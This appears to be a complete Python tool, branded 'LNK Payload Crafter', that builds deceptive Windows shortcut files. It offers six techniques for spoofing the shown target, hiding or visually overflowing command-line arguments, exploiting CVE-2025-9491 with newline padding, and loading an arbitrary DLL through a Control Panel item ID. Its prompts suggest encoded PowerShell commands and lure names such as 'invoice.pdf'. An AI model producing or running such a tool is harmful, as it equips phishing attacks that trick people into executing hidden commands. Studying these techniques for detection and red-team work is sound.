#!/usr/bin/env python3

import io
import os
import sys
import enum
from abc import ABC, abstractmethod
from dataclasses import dataclass
from enum import IntEnum
from functools import reduce
from typing import TypeVar


BANNER = r"""
    __    _   ____ __            ______
   / /   / | / / //_/_________ _/ __/ /_
  / /   /  |/ / ,<  / ___/ __ `/ /_/ __/
 / /___/ /|  / /| |/ /  / /_/ / __/ /_
/_____/_/ |_/_/ |_/_/   \__,_/_/  \__/

      LNK Payload Crafter
      Developed by Maverick | Inspired by NorthSec 2026
"""

ANSI_ENCODING = 'cp1252'


class ByteTools:
    T = TypeVar('T', bound=IntEnum)

    @staticmethod
    def create_bytes(integer: int, size: int) -> bytes:
        return integer.to_bytes(size, 'little')

    @staticmethod
    def resolve(flags: list) -> int:
        if not flags:
            return 0
        return reduce(lambda x, y: x | y, flags)

    @staticmethod
    def bytearray(values: list) -> bytes:
        return b''.join([ByteTools.create_bytes(v, 1) for v in values])


class SHELL_LINK_HEADER:
    HeaderSize = ByteTools.create_bytes(0x4C, 4)
    LinkCLSID = ByteTools.create_bytes(0x46000000000000c00000000000021401, 16)

    class LinkFlags(IntEnum):
        IGNORE = 0x00
        HasLinkTargetIDList = 0x01
        HasLinkInfo = 0x02
        HasName = 0x04
        HasRelativePath = 0x08
        HasWorkingDir = 0x10
        HasArguments = 0x20
        HasIconLocation = 0x40
        IsUnicode = 0x80
        ForceNoLinkInfo = 0x0100
        HasExpString = 0x0200
        RunInSeparateProcess = 0x0400
        Reserved0 = 0x0800
        HasDarwinId = 0x1000
        RunAsUser = 0x2000
        HasExpIcon = 0x4000
        NoPidlAlias = 0x8000
        Reserved1 = 0x010000
        RunWithShimLayer = 0x020000
        ForceNoLinkTrack = 0x040000
        EnableTargetMetadata = 0x080000
        DisableLinkPathTracking = 0x100000
        DisableKnownFolderTracking = 0x200000
        DisableKnownFolderAlias = 0x400000
        AllowLinkToLink = 0x800000
        UnaliasOnSave = 0x01000000
        PreferEnvironmentPath = 0x02000000
        KeepLocalIdListForUncTarget = 0x04000000

    class FileAttributes(IntEnum):
        FILE_ATTRIBUTE_READONLY = 0x01
        FILE_ATTRIBUTE_HIDDEN = 0x02
        FILE_ATTRIBUTE_SYSTEM = 0x04
        Reserved1 = 0x08
        FILE_ATTRIBUTE_DIRECTORY = 0x10
        FILE_ATTRIBUTE_ARCHIVE = 0x20
        Reserved2 = 0x40
        FILE_ATTRIBUTE_NORMAL = 0x80
        FILE_ATTRIBUTE_TEMPORARY = 0x0100
        FILE_ATTRIBUTE_SPARSE_FILE = 0x0200
        FILE_ATTRIBUTE_REPARSE_POINT = 0x0400
        FILE_ATTRIBUTE_COMPRESSED = 0x0800
        FILE_ATTRIBUTE_OFFLINE = 0x1000
        FILE_ATTRIBUTE_NOT_CONTENT_INDEXED = 0x2000
        FILE_ATTRIBUTE_ENCRYPTED = 0x4000

    class ShowCommand(IntEnum):
        SW_SHOWNORMAL = 0x01
        SW_SHOWMAXIMIZED = 0x03
        SW_SHOWMINNOACTIVE = 0x07

    @classmethod
    def write(cls, link_flags, file_attributes, show_command, icon_index=0):
        flags_val = link_flags if isinstance(link_flags, int) else ByteTools.resolve(link_flags)
        return (cls.HeaderSize +
                cls.LinkCLSID +
                ByteTools.create_bytes(flags_val, 4) +
                ByteTools.create_bytes(ByteTools.resolve(file_attributes), 4) +
                ByteTools.create_bytes(0x00, 8) +
                ByteTools.create_bytes(0x00, 8) +
                ByteTools.create_bytes(0x00, 8) +
                ByteTools.create_bytes(0x00, 4) +
                ByteTools.create_bytes(icon_index, 4) +
                ByteTools.create_bytes(show_command, 4) +
                ByteTools.create_bytes(0x00, 2) +
                ByteTools.create_bytes(0x00, 2) +
                ByteTools.create_bytes(0x00, 4) +
                ByteTools.create_bytes(0x00, 4))


class LINKTARGET_IDLIST:
    class ItemID:
        def __init__(self, target: bytes):
            self.target = target
            self.size = len(self.target) + 2

        def to_bytes(self):
            return ByteTools.create_bytes(self.size, 2) + self.target

    def __init__(self, targets):
        self.IDList = targets

    def IDListSize(self):
        return sum(x.size for x in self.IDList)

    def write(self):
        return (ByteTools.create_bytes(self.IDListSize() + 2, 2) +
                b''.join(item_id.to_bytes() for item_id in self.IDList) +
                ByteTools.create_bytes(0x00, 2))

    @staticmethod
    def path_to_idlist(path: str):
        if not path or len(path) < 3 or path[1] != ':' or path[2] != '\\':
            raise ValueError('Expected absolute path like C:\\..., got: %s' % path)
        path_parts = path.split('\\')
        has_file = '.' in path_parts[-1]
        folders = path_parts[1:-1] if has_file else path_parts[1:]
        result = ([LINKTARGET_IDLIST.ItemID(ITEM.COMPUTER),
                   LINKTARGET_IDLIST.ItemID(b'/' + path[0].encode(ANSI_ENCODING) + b':\\' + (b'\x00' * 22))] +
                  [LINKTARGET_IDLIST.ItemID(ITEM.generate_folder(part)) for part in folders])
        if has_file:
            result.append(LINKTARGET_IDLIST.ItemID(ITEM.generate_file(path_parts[-1])))
        return result


class ITEM:
    COMPUTER = ByteTools.bytearray([0x1F, 0x50, 0xE0, 0x4F, 0xD0, 0x20, 0xEA, 0x3A,
                                    0x69, 0x10, 0xA2, 0xD8, 0x08, 0x00, 0x2B, 0x30, 0x30, 0x9D])
    C_DRIVE = ByteTools.bytearray([0x2F, 0x43, 0x3A, 0x5C, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                   0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00])
    NETWORK = ByteTools.bytearray([0x1f, 0x58, 0x60, 0x2c, 0x8d, 0x20, 0xea, 0x3a,
                                   0x69, 0x10, 0xa2, 0xd7, 0x08, 0x00, 0x2b, 0x30, 0x30, 0x9d])
    CONTROL_PANEL = ByteTools.bytearray([0x1f, 0x70, 0x68, 0x06, 0xee, 0x26, 0x0a, 0xa0,
                                         0xd7, 0x44, 0x93, 0x71, 0xbe, 0xb0, 0x64, 0xc9, 0x86, 0x83])

    @staticmethod
    def generate_folder(folder_name: str) -> bytes:
        return (ByteTools.create_bytes(0x35, 2) +
                ByteTools.create_bytes(0x00, 4) +
                ByteTools.create_bytes(0x00, 4) +
                ByteTools.create_bytes(0x10, 2) +
                folder_name.encode('utf-16le') +
                ByteTools.create_bytes(0x00, 2))

    @staticmethod
    def generate_file(file_name: str) -> bytes:
        return (ByteTools.create_bytes(0x36, 2) +
                ByteTools.create_bytes(0x00, 4) +
                ByteTools.create_bytes(0x00, 4) +
                ByteTools.create_bytes(0x80, 2) +
                file_name.encode('utf-16le') +
                ByteTools.create_bytes(0x00, 2))


class LINK_INFO:
    class LinkInfoFlags(IntEnum):
        VolumeIDAndLocalBasePath = 1
        CommonNetworkRelativeLinkAndPathSuffix = 2

    class VolumeId:
        DriveType = 0x03
        DriveSerial = 0xBADC0DED
        VolumeLabelOffset = 0x10
        Data = ""

        def write(self):
            result = (ByteTools.create_bytes(self.DriveType, 4) +
                      ByteTools.create_bytes(self.DriveSerial, 4) +
                      ByteTools.create_bytes(self.VolumeLabelOffset, 4) +
                      self.Data.encode('utf-16le') +
                      ByteTools.create_bytes(0x00, 1))
            return ByteTools.create_bytes(len(result) + 4, 4) + result

    class NetworkRelativeLink:
        CommonNetworkRelativeLinkFlags = 0x02

        def write(self, dest: str):
            path = dest.rsplit('\\', 1)[0]
            result = (ByteTools.create_bytes(self.CommonNetworkRelativeLinkFlags, 4) +
                      ByteTools.create_bytes(0x14, 4) +
                      ByteTools.create_bytes(0x00, 4) +
                      ByteTools.create_bytes(0x002E0000, 4) +
                      path.encode(ANSI_ENCODING) +
                      ByteTools.create_bytes(0x00, 1))
            return ByteTools.create_bytes(len(result) + 4, 4) + result

    @classmethod
    def write(cls, link_info_flags, path: str):
        use_volume = LINK_INFO.LinkInfoFlags.VolumeIDAndLocalBasePath in link_info_flags
        use_network = LINK_INFO.LinkInfoFlags.CommonNetworkRelativeLinkAndPathSuffix in link_info_flags

        volume_block = (LINK_INFO.VolumeId().write() if use_volume
                        else LINK_INFO.NetworkRelativeLink().write(path))

        path_suffix = (path.encode(ANSI_ENCODING) if use_volume
                       else path.rsplit('\\', 1)[-1].encode(ANSI_ENCODING))
        common_path_suffix = path_suffix + ByteTools.create_bytes(0x00, 1)

        result = (ByteTools.create_bytes(ByteTools.resolve(link_info_flags), 4) +
                  ByteTools.create_bytes(0x1C if use_volume else 0, 4) +
                  ByteTools.create_bytes(28 if use_volume else 0, 4) +
                  ByteTools.create_bytes(28 if use_network else 0, 4) +
                  (ByteTools.create_bytes(28 + len(volume_block), 4) if use_volume else b'') +
                  volume_block +
                  common_path_suffix)
        return (ByteTools.create_bytes(len(result) + 8, 4) +
                ByteTools.create_bytes(0x1C, 4) +
                result)


def _extra_data(ansi_path: bytes, utf16_path: bytes) -> bytes:
    ansi_padded = ansi_path + ByteTools.create_bytes(0x00, 260 - len(ansi_path))
    utf16_padded = utf16_path + ByteTools.create_bytes(0x00, 520 - len(utf16_path))
    return (ByteTools.create_bytes(0x00000314, 4) +
            ByteTools.create_bytes(0xA0000001, 4) +
            ansi_padded +
            utf16_padded +
            ByteTools.create_bytes(0x00, 4))


def _write_string(text: str, encoding: str = 'utf-16le') -> bytes:
    encoded = text.encode(encoding)
    char_count = len(text) if encoding == 'utf-16le' else len(encoded)
    return ByteTools.create_bytes(char_count, 2) + encoded


@dataclass
class LnkDetails:
    target_path: str
    target_cmd: str
    fake_path: str
    icon_path: str
    icon_index: int
    output_path: str
    working_dir: str


class LnkWriter(ABC):
    @staticmethod
    @abstractmethod
    def _write_(f: io.BufferedWriter, lnk: LnkDetails):
        raise NotImplementedError

    @classmethod
    def write(cls, lnk: LnkDetails):
        with open(lnk.output_path, 'wb') as f:
            cls._write_(f, lnk)


class LnkWriterFakeTargetExe(LnkWriter):
    @staticmethod
    def _write_(f, lnk):
        FORBIDDEN = set('<>"|?*')
        fake = lnk.fake_path
        if not any(ch in FORBIDDEN for ch in fake):
            fake = f'"{fake}"'
            if lnk.target_cmd:
                fake += chr(8238)

        f.write(SHELL_LINK_HEADER.write(
            link_flags=[SHELL_LINK_HEADER.LinkFlags.HasLinkTargetIDList,
                        SHELL_LINK_HEADER.LinkFlags.HasArguments if lnk.target_cmd else SHELL_LINK_HEADER.LinkFlags.IGNORE,
                        SHELL_LINK_HEADER.LinkFlags.HasIconLocation,
                        SHELL_LINK_HEADER.LinkFlags.IsUnicode,
                        SHELL_LINK_HEADER.LinkFlags.HasExpString],
            file_attributes=[],
            show_command=SHELL_LINK_HEADER.ShowCommand.SW_SHOWNORMAL,
            icon_index=lnk.icon_index))
        f.write(LINKTARGET_IDLIST(LINKTARGET_IDLIST.path_to_idlist(lnk.target_path)).write())
        if lnk.target_cmd:
            f.write(_write_string(lnk.target_cmd))
        f.write(_write_string(lnk.icon_path))
        ansi_fake = fake.replace(chr(8238), chr(254)).encode(ANSI_ENCODING)
        f.write(_extra_data(ansi_fake, fake.encode('utf-16le')))


class LnkWriterDisableWithoutArguments(LnkWriter):
    @staticmethod
    def _write_(f, lnk):
        f.write(SHELL_LINK_HEADER.write(
            link_flags=[SHELL_LINK_HEADER.LinkFlags.HasLinkTargetIDList,
                        SHELL_LINK_HEADER.LinkFlags.HasWorkingDir if lnk.working_dir else SHELL_LINK_HEADER.LinkFlags.IGNORE,
                        SHELL_LINK_HEADER.LinkFlags.HasArguments if lnk.target_cmd else SHELL_LINK_HEADER.LinkFlags.IGNORE,
                        SHELL_LINK_HEADER.LinkFlags.HasIconLocation,
                        SHELL_LINK_HEADER.LinkFlags.IsUnicode,
                        SHELL_LINK_HEADER.LinkFlags.HasExpString],
            file_attributes=[],
            show_command=SHELL_LINK_HEADER.ShowCommand.SW_SHOWNORMAL,
            icon_index=lnk.icon_index))
        f.write(LINKTARGET_IDLIST(LINKTARGET_IDLIST.path_to_idlist(lnk.target_path)).write())
        if lnk.working_dir:
            f.write(_write_string(lnk.working_dir))
        if lnk.target_cmd:
            f.write(_write_string(lnk.target_cmd))
        f.write(_write_string(lnk.icon_path))
        f.write(_extra_data(b'', b''))


class LnkWriterOverflow(LnkWriter):
    @staticmethod
    def _write_(f, lnk):
        f.write(SHELL_LINK_HEADER.write(
            link_flags=[SHELL_LINK_HEADER.LinkFlags.HasLinkTargetIDList,
                        SHELL_LINK_HEADER.LinkFlags.HasLinkInfo,
                        SHELL_LINK_HEADER.LinkFlags.HasWorkingDir if lnk.working_dir else SHELL_LINK_HEADER.LinkFlags.IGNORE,
                        SHELL_LINK_HEADER.LinkFlags.HasArguments if lnk.target_cmd else SHELL_LINK_HEADER.LinkFlags.IGNORE,
                        SHELL_LINK_HEADER.LinkFlags.HasIconLocation,
                        SHELL_LINK_HEADER.LinkFlags.IsUnicode,
                        SHELL_LINK_HEADER.LinkFlags.HasExpString],
            file_attributes=[],
            show_command=SHELL_LINK_HEADER.ShowCommand.SW_SHOWNORMAL,
            icon_index=lnk.icon_index))
        f.write(LINKTARGET_IDLIST([
            LINKTARGET_IDLIST.ItemID(ITEM.COMPUTER),
            LINKTARGET_IDLIST.ItemID(ITEM.C_DRIVE),
            LINKTARGET_IDLIST.ItemID(ITEM.generate_file("C:\\" + "_" * 1000))
        ]).write())
        f.write(LINK_INFO.write([LINK_INFO.LinkInfoFlags.CommonNetworkRelativeLinkAndPathSuffix], path=lnk.target_path))
        if lnk.working_dir:
            f.write(_write_string(lnk.working_dir))
        if lnk.target_cmd:
            f.write(_write_string(lnk.target_cmd))
        f.write(_write_string(lnk.icon_path))
        fake = lnk.fake_path
        if lnk.target_cmd and len(fake) < 60:
            if not fake.endswith('"'):
                fake += '"'
            fake = fake.ljust(255, ' ')
        f.write(_extra_data(fake.encode(ANSI_ENCODING), fake.encode('utf-16le')))


class LnkWriterFakeExeDisabled(LnkWriter):
    @staticmethod
    def _write_(f, lnk):
        f.write(SHELL_LINK_HEADER.write(
            link_flags=[SHELL_LINK_HEADER.LinkFlags.HasLinkTargetIDList,
                        SHELL_LINK_HEADER.LinkFlags.HasWorkingDir if lnk.working_dir else SHELL_LINK_HEADER.LinkFlags.IGNORE,
                        SHELL_LINK_HEADER.LinkFlags.HasArguments if lnk.target_cmd else SHELL_LINK_HEADER.LinkFlags.IGNORE,
                        SHELL_LINK_HEADER.LinkFlags.HasIconLocation,
                        SHELL_LINK_HEADER.LinkFlags.HasExpString],
            file_attributes=[],
            show_command=SHELL_LINK_HEADER.ShowCommand.SW_SHOWNORMAL,
            icon_index=lnk.icon_index))
        f.write(LINKTARGET_IDLIST(LINKTARGET_IDLIST.path_to_idlist(lnk.fake_path)).write())
        if lnk.working_dir:
            f.write(_write_string(lnk.working_dir, ANSI_ENCODING))
        if lnk.target_cmd:
            f.write(_write_string(lnk.target_cmd, ANSI_ENCODING))
        f.write(_write_string(lnk.icon_path, ANSI_ENCODING))
        f.write(_extra_data(lnk.target_path.encode(ANSI_ENCODING), b''))


class LnkWriterCVE20259491(LnkWriter):
    @staticmethod
    def _write_(f, lnk):
        f.write(SHELL_LINK_HEADER.write(
            link_flags=[SHELL_LINK_HEADER.LinkFlags.HasArguments,
                        SHELL_LINK_HEADER.LinkFlags.HasIconLocation,
                        SHELL_LINK_HEADER.LinkFlags.HasExpString],
            file_attributes=[],
            show_command=SHELL_LINK_HEADER.ShowCommand.SW_SHOWNORMAL,
            icon_index=lnk.icon_index))
        padding = '\x0A\x0D' * 128
        padded_cmd = padding + lnk.target_cmd
        f.write(_write_string(padded_cmd, ANSI_ENCODING))
        f.write(_write_string(lnk.icon_path, ANSI_ENCODING))
        f.write(_extra_data(lnk.target_path.encode(ANSI_ENCODING),
                            lnk.target_path.encode('utf-16le')))


class LnkWriterConfigPanel(LnkWriter):
    @staticmethod
    def _write_(f, lnk):
        f.write(SHELL_LINK_HEADER.write(
            link_flags=[SHELL_LINK_HEADER.LinkFlags.HasLinkTargetIDList,
                        SHELL_LINK_HEADER.LinkFlags.HasIconLocation,
                        SHELL_LINK_HEADER.LinkFlags.EnableTargetMetadata],
            file_attributes=[],
            show_command=SHELL_LINK_HEADER.ShowCommand.SW_SHOWNORMAL,
            icon_index=lnk.icon_index))
        target_cmd = lnk.target_path
        fake_path = lnk.fake_path or ""
        comment = ""
        offset_to_fake = len(target_cmd) + 1
        offset_to_comment = offset_to_fake + len(fake_path)
        f.write(LINKTARGET_IDLIST([
            LINKTARGET_IDLIST.ItemID(ITEM.CONTROL_PANEL),
            LINKTARGET_IDLIST.ItemID(ByteTools.bytearray([0x01, 0x00, 0x84, 0x21, 0xde, 0x39, 0x05, 0x00, 0x00, 0x00])),
            LINKTARGET_IDLIST.ItemID(
                ByteTools.bytearray([0x00, 0x00]) +
                ByteTools.bytearray([0x37, 0xff, 0xff, 0xff]) +
                ByteTools.bytearray([0x00, 0x00, 0x00, 0x00]) +
                ByteTools.bytearray([0x00, 0x6a, 0x00, 0x00]) +
                ByteTools.bytearray([0x00, 0x00, 0x00, 0x00]) +
                ByteTools.create_bytes(offset_to_fake, 2) +
                ByteTools.create_bytes(offset_to_comment, 2) +
                target_cmd.encode('utf-16le') + ByteTools.bytearray([0x00, 0x00]) +
                fake_path.encode('utf-16le') + ByteTools.bytearray([0x00, 0x00]) +
                comment.encode('utf-16le') + ByteTools.bytearray([0x00, 0x00])
            )
        ]).write())
        f.write(_write_string(lnk.icon_path, ANSI_ENCODING))


class LnkType(enum.Enum):
    SPOOFEXE_SHOWARGS_ENABLETARGET = (
        LnkWriterFakeTargetExe,
        "Spoof the displayed exe, args remain visible in Properties, target field enabled",
        "Spoof EXE / Show Args / Enable Target",
        True, False, False
    )
    REALEXE_HIDEARGS_DISABLETARGET = (
        LnkWriterDisableWithoutArguments,
        "Real exe shown, args fully hidden, target field disabled",
        "Real EXE / Hide Args / Disable Target",
        False, False, True
    )
    SPOOFEXE_OVERFLOWARGS_DISABLETARGET = (
        LnkWriterOverflow,
        "Spoof exe, visually overflow args, target field disabled [NOT for Win11 24H2+]",
        "Spoof EXE / Overflow Args / Disable Target",
        True, False, False
    )
    SPOOFEXE_HIDEARGS_DISABLETARGET = (
        LnkWriterFakeExeDisabled,
        "Spoof exe, fully hide args, target field disabled",
        "Spoof EXE / Hide Args / Disable Target",
        True, False, False
    )
    CVE20259491 = (
        LnkWriterCVE20259491,
        "CVE-2025-9491, newline padding hides args, only exe shown in Properties",
        "CVE-2025-9491",
        False, True, True
    )
    SPOOFEXE_RUNDLL_DISABLETARGET = (
        LnkWriterConfigPanel,
        "Load arbitrary DLL via Control Panel trick, target field disabled",
        "Spoof EXE / RunDLL / Disable Target",
        True, False, False
    )

    @property
    def writer(self): return self.value[0]
    @property
    def description(self): return self.value[1]
    @property
    def label(self): return self.value[2]
    @property
    def needs_fake_path(self): return self.value[3]
    @property
    def needs_cmd(self): return self.value[4]
    @property
    def no_fake_path(self): return self.value[5]


DEFAULT_ICON = "%PROGRAMFILES(x86)%\\Microsoft\\Edge\\Application\\msedge.exe"
DEFAULT_ICON_INDEX = 11


def c(code, text):
    codes = {'red': '31', 'green': '32', 'yellow': '33', 'cyan': '36', 'bold': '1', 'dim': '2'}
    return f"\033[{codes[code]}m{text}\033[0m"


def prompt(label, required=True, default=None, hint=None):
    parts = [f"  {c('cyan', label)}"]
    if hint:
        parts.append(c('dim', f'({hint})'))
    if default:
        parts.append(c('dim', f'[{default}]'))
    if not required:
        parts.append(c('dim', '[optional]'))
    display = ' '.join(parts) + ' : '
    while True:
        val = input(display).strip()
        if not val and default:
            return default
        if not val and not required:
            return None
        if val:
            return val
        print(f"  {c('red', 'This field is required.')}")


def print_lnk_structure(lnk_type: LnkType, details: LnkDetails):
    flags_map = {
        LnkType.SPOOFEXE_SHOWARGS_ENABLETARGET:     ("0x000002E1", "HasLinkTargetIDList, HasArguments, HasIconLocation, IsUnicode, HasExpString"),
        LnkType.REALEXE_HIDEARGS_DISABLETARGET:      ("0x000002B3", "HasLinkTargetIDList, HasWorkingDir, HasArguments, HasIconLocation, IsUnicode, HasExpString"),
        LnkType.SPOOFEXE_OVERFLOWARGS_DISABLETARGET: ("0x000002E3", "HasLinkTargetIDList, HasLinkInfo, HasArguments, HasIconLocation, IsUnicode, HasExpString"),
        LnkType.SPOOFEXE_HIDEARGS_DISABLETARGET:     ("0x000002C1", "HasLinkTargetIDList, HasArguments, HasIconLocation, HasExpString"),
        LnkType.CVE20259491:                         ("0x00000260", "HasArguments, HasIconLocation, HasExpString"),
        LnkType.SPOOFEXE_RUNDLL_DISABLETARGET:       ("0x000800C1", "HasLinkTargetIDList, HasIconLocation, EnableTargetMetadata"),
    }
    flag_val, flag_names = flags_map.get(lnk_type, ("0x????????", "unknown"))

    rows = [
        ("ShellLinkHeader",   f"LinkFlags {c('green', flag_val)}: {flag_names}"),
        ("LinkTargetIDList",  details.target_path if lnk_type != LnkType.CVE20259491 else "(none)"),
        ("LinkInfo",          "CommonNetworkRelativeLink" if lnk_type == LnkType.SPOOFEXE_OVERFLOWARGS_DISABLETARGET else "(none)"),
        ("StringData/Args",   details.target_cmd or "(none)"),
        ("ExtraData/Fake",    f'"{details.fake_path}"' if details.fake_path else "(null)"),
    ]

    print()
    print(f"  {c('bold', 'LNK structure preview:')}")
    for section, value in rows:
        print(f"  {c('cyan', f'{section:<22}')}  {value}")
    print()


def build_interactive():
    print(c('bold', "\n  Select LNK type:\n"))
    types = list(LnkType)
    for i, t in enumerate(types):
        print(f"  {c('yellow', f'[{i + 1}]')} {c('bold', t.label)}")
        print(f"      {c('dim', t.description)}\n")

    while True:
        choice = input(f"  {c('cyan', 'Choice')} [1-{len(types)}] : ").strip()
        if choice.isdigit() and 1 <= int(choice) <= len(types):
            lnk_type = types[int(choice) - 1]
            break
        print(f"  {c('red', 'Invalid choice.')}")

    print(f"\n  {c('bold', f'Configuring: {lnk_type.label}')}\n")

    if lnk_type == LnkType.SPOOFEXE_RUNDLL_DISABLETARGET:
        target_path = prompt("Target DLL path", hint="e.g. C:\\Windows\\Temp\\payload.dll")
    else:
        target_path = prompt("Target executable", hint="e.g. C:\\Windows\\System32\\cmd.exe")

    target_cmd = None
    if not lnk_type.no_fake_path or lnk_type.needs_cmd:
        target_cmd = prompt(
            "Command-line arguments",
            required=lnk_type.needs_cmd,
            hint='/c powershell -enc <base64>' if lnk_type != LnkType.SPOOFEXE_RUNDLL_DISABLETARGET else None
        )

    fake_path = None
    if lnk_type.needs_fake_path:
        fake_path = prompt("Fake displayed path", hint="e.g. C:\\Users\\Public\\invoice.pdf")
    elif not lnk_type.no_fake_path and not lnk_type.needs_fake_path:
        fake_path = prompt("Fake displayed path", required=False, hint="optional spoof path")

    working_dir = prompt("Working directory", required=False, hint="e.g. C:\\Windows\\System32")

    print(f"\n  {c('bold', 'Icon settings')}\n")
    custom_icon = prompt(
        "Icon path",
        required=False,
        default=DEFAULT_ICON,
        hint=".exe or .ico"
    )
    icon_index = DEFAULT_ICON_INDEX
    if custom_icon and custom_icon != DEFAULT_ICON:
        icon_index = 0
        idx_in = prompt("Icon index", required=False, default="0", hint="index within icon file")
        if idx_in and idx_in.isdigit():
            icon_index = int(idx_in)

    output = prompt("Output filename", default="shortcut.lnk", hint="e.g. invoice.lnk")
    if not output.endswith('.lnk'):
        output += '.lnk'
    output = os.path.abspath(output)

    return lnk_type, LnkDetails(
        target_path=target_path,
        target_cmd=target_cmd,
        fake_path=fake_path or "",
        icon_path=custom_icon or DEFAULT_ICON,
        icon_index=icon_index,
        output_path=output,
        working_dir=working_dir or ""
    )


def validate(lnk_type: LnkType, details: LnkDetails):
    errors = []
    warnings = []

    if lnk_type.needs_fake_path and not details.fake_path:
        errors.append("Fake path is required for this LNK type")

    if lnk_type.needs_cmd and not details.target_cmd:
        errors.append("Command-line arguments are required for CVE-2025-9491")

    if lnk_type.no_fake_path and details.fake_path:
        warnings.append("Fake path is not used for this LNK type and will be ignored")

    if '%' in details.target_path and lnk_type not in [
        LnkType.SPOOFEXE_HIDEARGS_DISABLETARGET,
        LnkType.CVE20259491,
        LnkType.SPOOFEXE_RUNDLL_DISABLETARGET
    ]:
        errors.append("Target path cannot contain environment variables for this LNK type")

    if lnk_type == LnkType.SPOOFEXE_RUNDLL_DISABLETARGET:
        if not any(details.target_path.lower().endswith(x) for x in ['.dll', '.cpl']):
            warnings.append("Target path should point to a .dll or .cpl file")

    if lnk_type == LnkType.SPOOFEXE_OVERFLOWARGS_DISABLETARGET:
        warnings.append("Overflow method does NOT work on Windows 11 24H2 and later")

    if details.fake_path and len(details.fake_path.encode('utf-16le')) > 520:
        errors.append("Fake path is too long (max ~260 characters)")

    if details.target_path and not details.target_path[1:3] == ':\\' and lnk_type not in [
        LnkType.CVE20259491,
        LnkType.REALEXE_HIDEARGS_DISABLETARGET
    ]:
        if not details.target_path.startswith('%'):
            warnings.append("Target path does not look like an absolute Windows path (e.g. C:\\...)")

    return errors, warnings


def main():
    print(BANNER)

    try:
        lnk_type, details = build_interactive()
    except KeyboardInterrupt:
        print(f"\n\n  {c('yellow', 'Aborted.')}\n")
        sys.exit(0)

    errors, warnings = validate(lnk_type, details)

    if warnings:
        print()
        for w in warnings:
            print(f"  {c('yellow', '[!]')} {w}")

    if errors:
        print()
        for e in errors:
            print(f"  {c('red', '[-]')} {e}")
        print()
        sys.exit(1)

    print_lnk_structure(lnk_type, details)

    confirm = input(f"  {c('cyan', 'Generate LNK?')} [Y/n] : ").strip().lower()
    if confirm in ('n', 'no'):
        print(f"\n  {c('yellow', 'Cancelled.')}\n")
        sys.exit(0)

    try:
        lnk_type.writer.write(details)
        size = os.path.getsize(details.output_path)
        print(f"\n  {c('green', '[+]')} {c('bold', 'LNK generated:')} {details.output_path}")
        print(f"  {c('green', '[+]')} Size: {size} bytes\n")
    except Exception as e:
        print(f"\n  {c('red', '[-]')} Failed: {e}\n")
        sys.exit(1)


if __name__ == '__main__':
    main()
